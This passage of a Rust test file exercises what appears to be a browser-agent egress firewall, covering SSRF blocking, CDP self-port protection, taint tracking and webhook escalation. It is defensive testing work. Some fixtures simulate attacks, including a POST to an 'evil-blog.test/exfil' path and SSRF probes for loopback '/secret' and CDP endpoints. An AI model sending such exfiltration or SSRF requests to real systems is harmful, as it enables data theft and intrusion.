    let dot_localhost = UpstreamCdp::from_url("http://localhost.:9223").unwrap();
    assert!(dot_localhost.is_loopback());
    assert_eq!(dot_localhost.http_host_header(), "localhost:9223");
    assert!(!seen_upstream_hosts.lock().unwrap().is_empty());
}

// Regression caught (INV-05): Live EgressProxy wired with OverrideHostResolver
// (`--resolve .test=127.0.0.1`) still enforces unmodified validate_resolved_addrs:
// allows port-pinned allow_hosts, blocks unlisted loopback targets, and
// unconditionally blocks proxy + loopback upstream self-ports.
#[tokio::test]
async fn resolve_override_still_enforces_unmodified_ssrf_and_self_port_blocks() {
    let target_hits = Arc::new(AtomicUsize::new(0));
    let hits_srv = Arc::clone(&target_hits);
    let target_addr = start_async_http_server(move |_req| {
        let hits = Arc::clone(&hits_srv);
        async move {
            hits.fetch_add(1, Ordering::SeqCst);
            Response::builder()
                .status(StatusCode::OK)
                .body(Full::new(Bytes::from_static(b"ok")))
                .unwrap()
        }
    })
    .await;

    let fake_upstream_cdp = start_async_http_server(|_req| async {
        Response::builder()
            .status(StatusCode::OK)
            .body(Full::new(Bytes::from_static(b"raw-chromium-cdp")))
            .unwrap()
    })
    .await;

    let mut cfg = PolicyConfig::default();
    cfg.ssrf.allow_hosts = vec![
        format!("allowed.test:{}", target_addr.port()),
        // Even if someone mistakenly allowlists Chromium's loopback CDP port, self_ports denies it!
        format!("chromium-leak.test:{}", fake_upstream_cdp.port()),
    ];
    let config = Arc::new(cfg);
    let resolver = Arc::new(OverrideHostResolver::new(
        vec![HostResolveRule::parse(".test=127.0.0.1").unwrap()],
        Arc::new(SystemHostResolver),
    ));

    let proxy = EgressProxy::start(
        "127.0.0.1:0".parse().unwrap(),
        config,
        EgressOptions {
            resolver,
            self_ports: vec![fake_upstream_cdp.port()],
            hook: Arc::new(browsesieve::NoopEgressHook),
            audit: Arc::new(MemoryAuditSink::new()),
        },
    )
    .await
    .unwrap();

    // 1. Port-pinned allowlisted .test target succeeds.
    let ok_req = format!(
        "GET http://allowed.test:{}/ok HTTP/1.1\r\nHost: allowed.test:{}\r\nConnection: close\r\n\r\n",
        target_addr.port(),
        target_addr.port()
    );
    assert_eq!(send_raw_http(proxy.local_addr(), &ok_req).await.0, 200);
    assert_eq!(target_hits.load(Ordering::SeqCst), 1);

    // 2. Unlisted .test target resolving to 127.0.0.1 is blocked by SSRF CIDR gate.
    let denied_req = format!(
        "GET http://unlisted.test:{}/secret HTTP/1.1\r\nHost: unlisted.test:{}\r\nConnection: close\r\n\r\n",
        target_addr.port(),
        target_addr.port()
    );
    let (st_ssrf, body_ssrf) = send_raw_http(proxy.local_addr(), &denied_req).await;
    assert_eq!(st_ssrf, 403);
    assert!(body_ssrf.contains("ssrf_private_ip"));
    assert_eq!(target_hits.load(Ordering::SeqCst), 1);

    // 3. Loopback upstream CDP self-port is unconditionally blocked even when in ssrf.allow_hosts.
    let self_req = format!(
        "GET http://chromium-leak.test:{}/json/version HTTP/1.1\r\nHost: chromium-leak.test:{}\r\nConnection: close\r\n\r\n",
        fake_upstream_cdp.port(),
        fake_upstream_cdp.port()
    );
    let (st_self, body_self) = send_raw_http(proxy.local_addr(), &self_req).await;
    assert_eq!(st_self, 403);
    assert!(body_self.contains("ssrf_self_port_blocked"));

    proxy.shutdown().await;
}

// Regression caught (INV-06, INV-08, INV-09): CLI supports `browsesieve test [--json]`
// (exiting 0 with 3/3 JSON on stdout), bare flagless and `browsesieve run` modes
// (emitting `browsesieve_ready` JSONL strictly on stderr with 0 stdout bytes),
// fails closed on invalid `--resolve`/`--cdp-public-host`, and keeps release
// binary size strictly under 20 MB when built.
#[test]
fn cli_modes_stderr_only_logging_redteam_test_and_binary_size_budget() {
    let bin = env!("CARGO_BIN_EXE_browsesieve");

    // 1. `browsesieve test --json` exits 0 and emits valid 3/3 JSON report on stdout.
    let test_json_out = Command::new(bin).args(["test", "--json"]).output().unwrap();
    assert!(
        test_json_out.status.success(),
        "browsesieve test --json failed: stderr={}",
        String::from_utf8_lossy(&test_json_out.stderr)
    );
    let report: Value =
        serde_json::from_slice(&test_json_out.stdout).expect("stdout must be pure valid JSON");
    assert_eq!(report["passed"], 3);
    assert_eq!(report["total"], 3);
    assert_eq!(report["cases"].as_array().unwrap().len(), 3);

    // 2. `browsesieve test` (human table) exits 0.
    let test_plain_out = Command::new(bin).arg("test").output().unwrap();
    assert!(test_plain_out.status.success());
    let plain_stdout = String::from_utf8_lossy(&test_plain_out.stdout);
    assert!(plain_stdout.contains("3/3 exploits deterministically blocked"));

    // 3. Invalid --resolve and --cdp-public-host exit non-zero before binding.
    let bad_resolve = Command::new(bin)
        .args([
            "run",
            "--egress-listen",
            "127.0.0.1:0",
            "--cdp-listen",
            "127.0.0.1:0",
            "--resolve",
            "*=127.0.0.1",
        ])
        .output()
        .unwrap();
    assert!(!bad_resolve.status.success());

    let bad_pub_host = Command::new(bin)
        .args([
            "run",
            "--egress-listen",
            "127.0.0.1:0",
            "--cdp-listen",
            "127.0.0.1:0",
            "--cdp-public-host",
            "0.0.0.0:9222",
        ])
        .output()
        .unwrap();
    assert!(!bad_pub_host.status.success());

    // 4. Both `browsesieve run` and bare flagless `browsesieve` emit `browsesieve_ready`
    //    JSONL strictly on stderr and produce ZERO bytes on stdout (INV-06, INV-08).
    for args in [
        vec![
            "run",
            "--egress-listen",
            "127.0.0.1:0",
            "--cdp-listen",
            "127.0.0.1:0",
            "--profile",
            "playwright",
            "--resolve",
            ".test=127.0.0.1",
        ],
        vec![
            "--egress-listen",
            "127.0.0.1:0",
            "--cdp-listen",
            "127.0.0.1:0",
        ],
    ] {
        let mut child = Command::new(bin)
            .args(&args)
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();

        let stderr = child.stderr.take().unwrap();
        let mut stdout = child.stdout.take().unwrap();
        let (tx, rx) = mpsc::channel::<String>();
        let reader_handle = std::thread::spawn(move || {
            let reader = BufReader::new(stderr);
            for line in reader.lines().map_while(Result::ok) {
                let is_ready = line.contains("browsesieve_ready");
                let _ = tx.send(line);
                if is_ready {
                    break;
                }
            }
        });

        let mut ready_line = None;
        let deadline = std::time::Instant::now() + Duration::from_secs(5);
        while std::time::Instant::now() < deadline {
            match rx.recv_timeout(Duration::from_millis(200)) {
                Ok(line) if line.contains("browsesieve_ready") => {
                    ready_line = Some(line);
                    break;
                }
                Ok(_) => continue,
                Err(mpsc::RecvTimeoutError::Timeout) => continue,
                Err(mpsc::RecvTimeoutError::Disconnected) => break,
            }
        }

        let _ = child.kill();
        let _ = child.wait();
        let _ = reader_handle.join();

        let ready = ready_line.expect("expected browsesieve_ready JSONL line on stderr");
        let parsed: Value = serde_json::from_str(&ready)
            .expect("browsesieve_ready stderr line must be valid JSONL");
        assert_eq!(parsed["fields"]["message"], "browsesieve_ready");

        let mut stdout_bytes = Vec::new();
        stdout.read_to_end(&mut stdout_bytes).unwrap();
        assert!(
            stdout_bytes.is_empty(),
            "browsesieve run ({args:?}) must write ZERO bytes to stdout, got: {:?}",
            String::from_utf8_lossy(&stdout_bytes)
        );
    }

    // 5. Release binary size check (< 20 MB when target/release/browsesieve exists).
    let release_bin = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("target")
        .join("release")
        .join("browsesieve");
    if let Ok(meta) = std::fs::metadata(&release_bin) {
        assert!(
            meta.len() < 20 * 1024 * 1024,
            "release binary must be < 20 MB, got {} bytes",
            meta.len()
        );
    }
}

// Regression caught (INV-03, INV-04): Dynamically registered ephemeral proxy
// self-ports block webhook evaluation before TCP connect, and same-origin UGC
// writes escalate to webhook when on_tainted_cross_origin_write == webhook while
// capacity overflow never delegates to an always-allow webhook.
#[tokio::test]
async fn dynamic_self_port_ugc_write_webhook_and_overflow_non_override() {
    let webhook_calls = Arc::new(AtomicUsize::new(0));
    let calls_srv = Arc::clone(&webhook_calls);
    let webhook_reasons: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
    let reasons_srv = Arc::clone(&webhook_reasons);

    let webhook_addr = start_async_http_server(move |req| {
        let calls = Arc::clone(&calls_srv);
        let reasons = Arc::clone(&reasons_srv);
        async move {
            calls.fetch_add(1, Ordering::SeqCst);
            let bytes = req.into_body().collect().await.unwrap().to_bytes();
            if let Ok(v) = serde_json::from_slice::<Value>(&bytes) {
                if let Some(r) = v.get("reason").and_then(Value::as_str) {
                    reasons.lock().unwrap().push(r.to_owned());
                }
            }
            Response::builder()
                .status(StatusCode::OK)
                .body(Full::new(Bytes::from_static(br#"{"decision":"allow"}"#)))
                .unwrap()
        }
    })
    .await;

    // 1. Dynamic register_self_port blocks webhook recursion after construction.
    let audit = Arc::new(MemoryAuditSink::new());
    let dyn_cfg = WebhookConfig {
        enabled: true,
        url: Some(format!("http://{webhook_addr}/eval")),
        ..WebhookConfig::default()
    };
    let dyn_client = WebhookClient::new(dyn_cfg, HashSet::new(), audit.clone()).unwrap();
    dyn_client.register_self_port(webhook_addr.port());
    assert_eq!(
        dyn_client.evaluate(&sample_webhook_request()).await,
        WebhookOutcome::Deny {
            reason: "webhook_self_port_blocked".to_owned()
        }
    );
    assert_eq!(webhook_calls.load(Ordering::SeqCst), 0);

    // 2. TaintedSameOriginUgcWrite escalates to webhook when configured.
    let gh_addr = start_async_http_server(|_req| async {
        Response::builder()
            .status(StatusCode::OK)
            .body(Full::new(Bytes::from_static(b"ok")))
            .unwrap()
    })
    .await;

    let yaml = format!(
        r#"
version: 1
ssrf:
  allow_hosts:
    - "github.test:{gh_port}"
origins:
  trusted_sensitive:
    - "github.test"
  ugc_paths:
    - "github.test/*/issues/*"
taint:
  on_tainted_cross_origin_write: webhook
  on_tainted_sensitive_nav: webhook
webhook:
  enabled: true
  url: "http://{webhook_addr}/eval"
  timeout_ms: 2000
"#,
        gh_port = gh_addr.port()
    );
    let config = Arc::new(PolicyConfig::from_yaml_str(&yaml).unwrap());
    let wh_client = Arc::new(
        WebhookClient::new(config.webhook.clone(), HashSet::new(), audit.clone()).unwrap(),
    );
    let firewall = Arc::new(SessionFirewall::with_webhook(
        Arc::clone(&config),
        audit.clone(),
        Some(Arc::clone(&wh_client)),
    ));
    let resolver = Arc::new(OverrideHostResolver::new(
        vec![HostResolveRule::parse(".test=127.0.0.1").unwrap()],
        Arc::new(SystemHostResolver),
    ));
    let proxy = EgressProxy::start(
        "127.0.0.1:0".parse().unwrap(),
        Arc::clone(&config),
        EgressOptions {
            resolver,
            self_ports: Vec::new(),
            hook: Arc::clone(&firewall) as Arc<dyn EgressHook>,
            audit: audit.clone(),
        },
    )
    .await
    .unwrap();

    // Read UGC issue route on github.test -> activates TAINT_FLAG_READ_UGC only.
    let ugc_get = format!(
        "GET http://github.test:{}/org/repo/issues/1 HTTP/1.1\r\nHost: github.test:{}\r\nConnection: close\r\n\r\n",
        gh_addr.port(),
        gh_addr.port()
    );
    assert_eq!(send_raw_http(proxy.local_addr(), &ugc_get).await.0, 200);

    // Same-origin POST on github.test -> triggers tainted_same_origin_ugc_write -> approved by webhook!
    let ugc_post = format!(
        "POST http://github.test:{}/org/repo/issues/1/comments HTTP/1.1\r\nHost: github.test:{}\r\nContent-Length: 2\r\nConnection: close\r\n\r\nhi",
        gh_addr.port(),
        gh_addr.port()
    );
    assert_eq!(send_raw_http(proxy.local_addr(), &ugc_post).await.0, 200);
    assert_eq!(
        *webhook_reasons.lock().unwrap(),
        vec!["tainted_same_origin_ugc_write"]
    );

    // 3. Capacity overflow (exceeding DEFAULT_MAX_CTX = 4 contexts) MUST fail closed
    //    deterministically without invoking the always-allow webhook!
    let calls_before_overflow = webhook_calls.load(Ordering::SeqCst);
    for ctx_idx in 1..=5 {
        let req = format!(
            "GET http://github.test:{}/settings HTTP/1.1\r\n\
             Host: github.test:{}\r\n\
             Proxy-Authorization: BrowseSieve ctx=ctx-{ctx_idx}\r\n\
             Connection: close\r\n\r\n",
            gh_addr.port(),
            gh_addr.port()
        );
        let (st, body) = send_raw_http(proxy.local_addr(), &req).await;
        if ctx_idx == 5 {
            assert_eq!(st, 403);
            assert!(body.contains("taint_capacity_exhausted"));
        }
    }
    assert!(firewall.is_overflowed());
    let post_after_overflow = format!(
        "POST http://github.test:{}/org/repo/issues/1/comments HTTP/1.1\r\n\
         Host: github.test:{}\r\n\
         Content-Length: 2\r\n\
         Connection: close\r\n\r\nhi",
        gh_addr.port(),
        gh_addr.port()
    );
    let (st_ov, body_ov) = send_raw_http(proxy.local_addr(), &post_after_overflow).await;
    assert_eq!(st_ov, 403);
    assert!(body_ov.contains("taint_capacity_exhausted"));
    assert_eq!(
        webhook_calls.load(Ordering::SeqCst),
        calls_before_overflow,
        "capacity overflow must NEVER consult external webhooks"
    );

    proxy.shutdown().await;

    // 4. Regression (F-002): Multi-context conservative join MUST probe EVERY
    //    active context so when ctx-1 triggers a webhook-eligible denial while
    //    ctx-2 is at DEFAULT_MAX_TABS capacity, an untagged egress POST latches
    //    taint_capacity_exhausted and invokes the webhook 0 times.
    let f002_yaml = format!(
        r#"
version: 1
ssrf:
  allow_hosts:
    - "evil-blog.test:{gh_port}"
    - "github.test:{gh_port}"
origins:
  trusted_sensitive:
    - "github.test"
  trusted_public:
    - "public-docs.test"
  ugc_paths:
    - "github.test/*/issues/*"
taint:
  on_tainted_cross_origin_write: webhook
  on_tainted_sensitive_nav: webhook
webhook:
  enabled: true
  url: "http://{webhook_addr}/eval"
  timeout_ms: 2000
"#,
        gh_port = gh_addr.port()
    );
    let f002_cfg = Arc::new(PolicyConfig::from_yaml_str(&f002_yaml).unwrap());
    let f002_wh = Arc::new(
        WebhookClient::new(f002_cfg.webhook.clone(), HashSet::new(), audit.clone()).unwrap(),
    );
    let f002_fw = Arc::new(SessionFirewall::with_webhook(
        Arc::clone(&f002_cfg),
        audit.clone(),
        Some(Arc::clone(&f002_wh)),
    ));

    // Slot 0 (ctx-1): 1 untrusted tab (< 16) -> tainted with TAINT_FLAG_READ_UNTRUSTED.
    let attach_ctx1 = json!({
        "method": "Target.attachedToTarget",
        "params": {
            "sessionId": "S-CTX1-0",
            "targetInfo": {
                "targetId": "T-CTX1-0",
                "browserContextId": "ctx-1",
                "url": "http://evil-blog.test/post"
            }
        }
    });
    let _ = f002_fw.on_upstream_frame(1, &attach_ctx1.to_string());

    // Slot 1 (ctx-2): fill all DEFAULT_MAX_TABS (16) tab slots with non-zero tab_ids.
    for i in 0..DEFAULT_MAX_TABS {
        let attach_ctx2 = json!({
            "method": "Target.attachedToTarget",
            "params": {
                "sessionId": format!("S-CTX2-{i}"),
                "targetInfo": {
                    "targetId": format!("T-CTX2-{i}"),
                    "browserContextId": "ctx-2",
                    "url": "http://public-docs.test/doc"
                }
            }
        });
        let _ = f002_fw.on_upstream_frame(1, &attach_ctx2.to_string());
    }
    assert!(
        !f002_fw.is_overflowed(),
        "16 tabs in ctx-2 must fit exactly before untagged tab_id=0 arrives"
    );

    let f002_resolver = Arc::new(OverrideHostResolver::new(
        vec![HostResolveRule::parse(".test=127.0.0.1").unwrap()],
        Arc::new(SystemHostResolver),
    ));
    let f002_proxy = EgressProxy::start(
        "127.0.0.1:0".parse().unwrap(),
        Arc::clone(&f002_cfg),
        EgressOptions {
            resolver: f002_resolver,
            self_ports: Vec::new(),
            hook: Arc::clone(&f002_fw) as Arc<dyn EgressHook>,
            audit: audit.clone(),
        },
    )
    .await
    .unwrap();

    let calls_before_f002 = webhook_calls.load(Ordering::SeqCst);
    let untagged_post = format!(
        "POST http://evil-blog.test:{}/submit HTTP/1.1\r\nHost: evil-blog.test:{}\r\nContent-Length: 2\r\nConnection: close\r\n\r\nhi",
        gh_addr.port(),
        gh_addr.port()
    );
    let (st_f002, body_f002) = send_raw_http(f002_proxy.local_addr(), &untagged_post).await;
    assert_eq!(st_f002, 403);
    assert!(
        body_f002.contains("taint_capacity_exhausted"),
        "ctx-2 MAX_TABS exhaustion must not be masked by ctx-1 webhook-eligible denial (F-002), got: {body_f002}"
    );
    assert!(f002_fw.is_overflowed());
    assert_eq!(
        webhook_calls.load(Ordering::SeqCst),
        calls_before_f002,
        "F-002 capacity exhaustion must invoke the webhook 0 times"
    );
    f002_proxy.shutdown().await;

    // 5. Regression (F-002 strictness ordering): an earlier UGC-only context returning
    //    TaintedSameOriginUgcWrite must not mask a later untrusted-tainted context's
    //    TaintedCrossOriginWrite.
    let prio_fw = Arc::new(SessionFirewall::with_webhook(
        Arc::clone(&f002_cfg),
        audit.clone(),
        Some(f002_wh),
    ));
    let prio_resolver = Arc::new(OverrideHostResolver::new(
        vec![HostResolveRule::parse(".test=127.0.0.1").unwrap()],
        Arc::new(SystemHostResolver),
    ));
    let prio_proxy = EgressProxy::start(
        "127.0.0.1:0".parse().unwrap(),
        Arc::clone(&f002_cfg),
        EgressOptions {
            resolver: prio_resolver,
            self_ports: Vec::new(),
            hook: Arc::clone(&prio_fw) as Arc<dyn EgressHook>,
            audit,
        },
    )
    .await
    .unwrap();

    // Slot 0 (ctx-ugc): UGC-only read on github.test.
    let ugc_ctx_get = format!(
        "GET http://github.test:{}/org/repo/issues/5 HTTP/1.1\r\n\
         Host: github.test:{}\r\n\
         Proxy-Authorization: BrowseSieve ctx=ctx-ugc\r\n\
         Connection: close\r\n\r\n",
        gh_addr.port(),
        gh_addr.port()
    );
    assert_eq!(
        send_raw_http(prio_proxy.local_addr(), &ugc_ctx_get).await.0,
        200
    );

    // Slot 1 (ctx-untrusted): untrusted read on evil-blog.test.
    let untrusted_ctx_get = format!(
        "GET http://evil-blog.test:{}/post HTTP/1.1\r\n\
         Host: evil-blog.test:{}\r\n\
         Proxy-Authorization: BrowseSieve ctx=ctx-untrusted\r\n\
         Connection: close\r\n\r\n",
        gh_addr.port(),
        gh_addr.port()
    );
    assert_eq!(
        send_raw_http(prio_proxy.local_addr(), &untrusted_ctx_get)
            .await
            .0,
        200
    );

    webhook_reasons.lock().unwrap().clear();
    let untagged_gh_post = format!(
        "POST http://github.test:{}/org/repo/issues/5/comments HTTP/1.1\r\n\
         Host: github.test:{}\r\n\
         Content-Length: 2\r\n\
         Connection: close\r\n\r\nhi",
        gh_addr.port(),
        gh_addr.port()
    );
    assert_eq!(
        send_raw_http(prio_proxy.local_addr(), &untagged_gh_post)
            .await
            .0,
        200
    );
    assert_eq!(
        *webhook_reasons.lock().unwrap(),
        vec!["tainted_cross_origin_write"],
        "untrusted-tainted ctx-untrusted must outrank UGC-only ctx-ugc (F-002)"
    );
    prio_proxy.shutdown().await;
}

// Regression caught (F-003): Webhook-approved TrustedSensitive navigation/CONNECT
// commits TAINT_FLAG_OBSERVED_SENSITIVE into TaintKernel, and webhook-approved
// UntrustedExternal writes from a UGC-only session commit TAINT_FLAG_READ_UNTRUSTED
// plus non-evicting provenance up to DEFAULT_MAX_PROV saturation.
#[tokio::test]
async fn webhook_allow_commits_sensitive_nav_connect_and_untrusted_max_prov_saturation() {
    let seen_payloads: Arc<Mutex<Vec<Value>>> = Arc::new(Mutex::new(Vec::new()));
    let seen_srv = Arc::clone(&seen_payloads);
    let webhook_addr = start_async_http_server(move |req| {
        let seen = Arc::clone(&seen_srv);
        async move {
            let bytes = req.into_body().collect().await.unwrap().to_bytes();
            if let Ok(v) = serde_json::from_slice::<Value>(&bytes) {
                seen.lock().unwrap().push(v);
            }
            Response::builder()
                .status(StatusCode::OK)
                .body(Full::new(Bytes::from_static(br#"{"decision":"allow"}"#)))
                .unwrap()
        }
    })
    .await;

    let backend_addr = start_async_http_server(|_req| async {
        Response::builder()
            .status(StatusCode::OK)
            .body(Full::new(Bytes::from_static(b"ok")))
            .unwrap()
    })
    .await;
    let bport = backend_addr.port();

    // Part A: CDP Page.navigate + HTTPS CONNECT to TrustedSensitive set TAINT_FLAG_OBSERVED_SENSITIVE.
    let yaml_a = format!(
        r#"
version: 1
ssrf:
  allow_hosts:
    - "evil-blog.test:{bport}"
    - "trusted-mail.test:{bport}"
origins:
  trusted_sensitive:
    - "trusted-mail.test"
taint:
  on_tainted_cross_origin_write: webhook
  on_tainted_sensitive_nav: webhook
webhook:
  enabled: true
  url: "http://{webhook_addr}/eval"
  timeout_ms: 2000
"#
    );
    let cfg_a = Arc::new(PolicyConfig::from_yaml_str(&yaml_a).unwrap());
    let audit_a = Arc::new(MemoryAuditSink::new());
    let wh_a = Arc::new(
        WebhookClient::new(cfg_a.webhook.clone(), HashSet::new(), audit_a.clone()).unwrap(),
    );
    let fw_a = Arc::new(SessionFirewall::with_webhook(
        Arc::clone(&cfg_a),
        audit_a.clone(),
        Some(Arc::clone(&wh_a)),
    ));
    let resolver_a = Arc::new(OverrideHostResolver::new(
        vec![HostResolveRule::parse(".test=127.0.0.1").unwrap()],
        Arc::new(SystemHostResolver),
    ));
    let egress_a = EgressProxy::start(
        "127.0.0.1:0".parse().unwrap(),
        Arc::clone(&cfg_a),
        EgressOptions {
            resolver: resolver_a,
            self_ports: Vec::new(),
            hook: Arc::clone(&fw_a) as Arc<dyn EgressHook>,
            audit: audit_a.clone(),
        },
    )
    .await
    .unwrap();

    let mock_cdp_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let mock_cdp_addr = mock_cdp_listener.local_addr().unwrap();
    tokio::spawn(async move {
        while let Ok((stream, _)) = mock_cdp_listener.accept().await {
            tokio::spawn(async move {
                if let Ok(mut ws) = tokio_tungstenite::accept_async(stream).await {
                    while let Some(Ok(Message::Text(txt))) = ws.next().await {
                        if let Ok(v) = serde_json::from_str::<Value>(&txt) {
                            let reply = json!({"id": v["id"], "result": {"ok": true}});
                            let _ = ws.send(Message::Text(reply.to_string().into())).await;
                        }
                    }
                }
            });
        }
    });
    let cdp_a = CdpProxy::start(
        "127.0.0.1:0".parse().unwrap(),
        UpstreamCdp::from_url(&format!("http://{mock_cdp_addr}")).unwrap(),
        Arc::clone(&cfg_a),
        Arc::clone(&fw_a) as Arc<dyn CdpHook>,
        audit_a.clone(),
    )
    .await
    .unwrap();

    // Taint default context via evil-blog.test (TAINT_FLAG_OBSERVED_SENSITIVE == 0).
    let taint_get = format!(
        "GET http://evil-blog.test:{bport}/ HTTP/1.1\r\nHost: evil-blog.test:{bport}\r\nConnection: close\r\n\r\n"
    );
    assert_eq!(
        send_raw_http(egress_a.local_addr(), &taint_get).await.0,
        200
    );
    assert_eq!(
        fw_a.context_taint_flags("default") & TAINT_FLAG_OBSERVED_SENSITIVE,
        0
    );

    // Webhook-approved CDP Page.navigate to TrustedSensitive sets TAINT_FLAG_OBSERVED_SENSITIVE.
    let (mut ws, _) = tokio_tungstenite::connect_async(cdp_a.ws_endpoint("/devtools/browser/1"))
        .await
        .unwrap();
    let nav = json!({
        "id": 1,
        "method": "Page.navigate",
        "params": {"url": format!("http://trusted-mail.test:{bport}/inbox")}
    });
    ws.send(Message::Text(nav.to_string().into()))
        .await
        .unwrap();
    let Message::Text(nav_reply) = ws.next().await.unwrap().unwrap() else {
        panic!("expected text reply");
    };
    assert!(serde_json::from_str::<Value>(&nav_reply)
        .unwrap()
        .get("result")
        .is_some());
    assert_ne!(
        fw_a.context_taint_flags("default") & TAINT_FLAG_OBSERVED_SENSITIVE,
        0,
        "webhook-approved Page.navigate to TrustedSensitive must set TAINT_FLAG_OBSERVED_SENSITIVE"
    );

    // Follow-up webhook request observes TAINT_FLAG_OBSERVED_SENSITIVE set.
    let followup_post = format!(
        "POST http://evil-blog.test:{bport}/exfil HTTP/1.1\r\nHost: evil-blog.test:{bport}\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok"
    );
    assert_eq!(
        send_raw_http(egress_a.local_addr(), &followup_post).await.0,
        200
    );
    let last_flags = seen_payloads.lock().unwrap().last().unwrap()["taint_flags"]
        .as_u64()
        .unwrap() as u32;
    assert_ne!(last_flags & TAINT_FLAG_OBSERVED_SENSITIVE, 0);

    let _ = ws.close(None).await;
    cdp_a.shutdown().await;
    egress_a.shutdown().await;

    // Separate tainted firewall: webhook-approved CONNECT to TrustedSensitive also sets TAINT_FLAG_OBSERVED_SENSITIVE.
    let fw_conn = Arc::new(SessionFirewall::with_webhook(
        Arc::clone(&cfg_a),
        audit_a.clone(),
        Some(wh_a),
    ));
    let resolver_conn = Arc::new(OverrideHostResolver::new(
        vec![HostResolveRule::parse(".test=127.0.0.1").unwrap()],
        Arc::new(SystemHostResolver),
    ));
    let egress_conn = EgressProxy::start(
        "127.0.0.1:0".parse().unwrap(),
        Arc::clone(&cfg_a),
        EgressOptions {
            resolver: resolver_conn,
            self_ports: Vec::new(),
            hook: Arc::clone(&fw_conn) as Arc<dyn EgressHook>,
            audit: audit_a,
        },
    )
    .await
    .unwrap();
    assert_eq!(
        send_raw_http(egress_conn.local_addr(), &taint_get).await.0,
        200
    );
    assert_eq!(
        fw_conn.context_taint_flags("default") & TAINT_FLAG_OBSERVED_SENSITIVE,
        0
    );
    let conn_st = send_connect_status(
        egress_conn.local_addr(),
        &format!("trusted-mail.test:{bport}"),
    )
    .await;
    assert_eq!(conn_st, 200);
    assert_ne!(
        fw_conn.context_taint_flags("default") & TAINT_FLAG_OBSERVED_SENSITIVE,
        0,
        "webhook-approved CONNECT to TrustedSensitive must set TAINT_FLAG_OBSERVED_SENSITIVE"
    );
    egress_conn.shutdown().await;

    // Part B: UGC-only session + webhook-approved UntrustedExternal POST commits
    // TAINT_FLAG_READ_UNTRUSTED + prov_origins and saturates DEFAULT_MAX_PROV fail-closed.
    let mut cfg_b = PolicyConfig::default();
    cfg_b.ssrf.allow_hosts.push(format!("github.test:{bport}"));
    for i in 0..DEFAULT_MAX_PROV {
        cfg_b
            .ssrf
            .allow_hosts
            .push(format!("untrusted-{i}.test:{bport}"));
    }
    cfg_b.origins.trusted_sensitive = vec!["github.test".to_owned()];
    cfg_b.origins.ugc_paths = vec!["github.test/*/issues/*".to_owned()];
    cfg_b.taint.on_tainted_cross_origin_write = browsesieve::config::TaintAction::Webhook;
    cfg_b.webhook = WebhookConfig {
        enabled: true,
        url: Some(format!("http://{webhook_addr}/eval")),
        ..WebhookConfig::default()
    };
    cfg_b.validate().unwrap();
    let cfg_b = Arc::new(cfg_b);
    let audit_b = Arc::new(MemoryAuditSink::new());
    let wh_b = Arc::new(
        WebhookClient::new(cfg_b.webhook.clone(), HashSet::new(), audit_b.clone()).unwrap(),
    );
    let fw_b = Arc::new(SessionFirewall::with_webhook(
        Arc::clone(&cfg_b),
        audit_b.clone(),
        Some(wh_b),
    ));
    let resolver_b = Arc::new(OverrideHostResolver::new(
        vec![HostResolveRule::parse(".test=127.0.0.1").unwrap()],
        Arc::new(SystemHostResolver),
    ));
    let egress_b = EgressProxy::start(
        "127.0.0.1:0".parse().unwrap(),
        Arc::clone(&cfg_b),
        EgressOptions {
            resolver: resolver_b,
            self_ports: Vec::new(),
            hook: Arc::clone(&fw_b) as Arc<dyn EgressHook>,
            audit: audit_b,
        },
    )
    .await
    .unwrap();

    // 1. UGC-only read on github.test fills prov_origins[0] with TAINT_FLAG_READ_UGC only.
    let ugc_get = format!(
        "GET http://github.test:{bport}/org/repo/issues/1 HTTP/1.1\r\nHost: github.test:{bport}\r\nConnection: close\r\n\r\n"
    );
    assert_eq!(send_raw_http(egress_b.local_addr(), &ugc_get).await.0, 200);
    assert_eq!(
        fw_b.context_taint_flags("default") & TAINT_FLAG_READ_UNTRUSTED,
        0
    );

    // 2. Webhook-approved POST to untrusted-0.test commits TAINT_FLAG_READ_UNTRUSTED & prov_origins[1].
    let u0_post = format!(
        "POST http://untrusted-0.test:{bport}/hook HTTP/1.1\r\nHost: untrusted-0.test:{bport}\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok"
    );
    assert_eq!(send_raw_http(egress_b.local_addr(), &u0_post).await.0, 200);
    assert_ne!(
        fw_b.context_taint_flags("default") & TAINT_FLAG_READ_UNTRUSTED,
        0,
        "webhook-approved UntrustedExternal POST must set TAINT_FLAG_READ_UNTRUSTED"
    );

    // 3. Follow-up same-origin POST on github.test is now classified as tainted_cross_origin_write.
    seen_payloads.lock().unwrap().clear();
    let gh_post = format!(
        "POST http://github.test:{bport}/org/repo/issues/1/comments HTTP/1.1\r\nHost: github.test:{bport}\r\nContent-Length: 2\r\nConnection: close\r\n\r\nhi"
    );
    assert_eq!(send_raw_http(egress_b.local_addr(), &gh_post).await.0, 200);
    assert_eq!(
        seen_payloads.lock().unwrap().last().unwrap()["reason"],
        "tainted_cross_origin_write"
    );

    // 4. Fill remaining provenance slots (untrusted-1..14 => 16 total) and verify
    //    untrusted-15 (17th distinct tainting origin) saturates MAX_PROV fail-closed!
    for i in 1..DEFAULT_MAX_PROV {
        let post = format!(
            "POST http://untrusted-{i}.test:{bport}/hook HTTP/1.1\r\nHost: untrusted-{i}.test:{bport}\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok"
        );
        let (st, body) = send_raw_http(egress_b.local_addr(), &post).await;
        if i < DEFAULT_MAX_PROV - 1 {
            assert_eq!(st, 200, "origin #{i} should fit in MAX_PROV");
        } else {
            assert_eq!(
                st, 403,
                "17th distinct tainting origin must saturate MAX_PROV"
            );
            assert!(
                body.contains("taint_capacity_exhausted"),
                "expected taint_capacity_exhausted, got: {body}"
            );
            assert!(fw_b.is_overflowed());
        }
    }

    egress_b.shutdown().await;
}
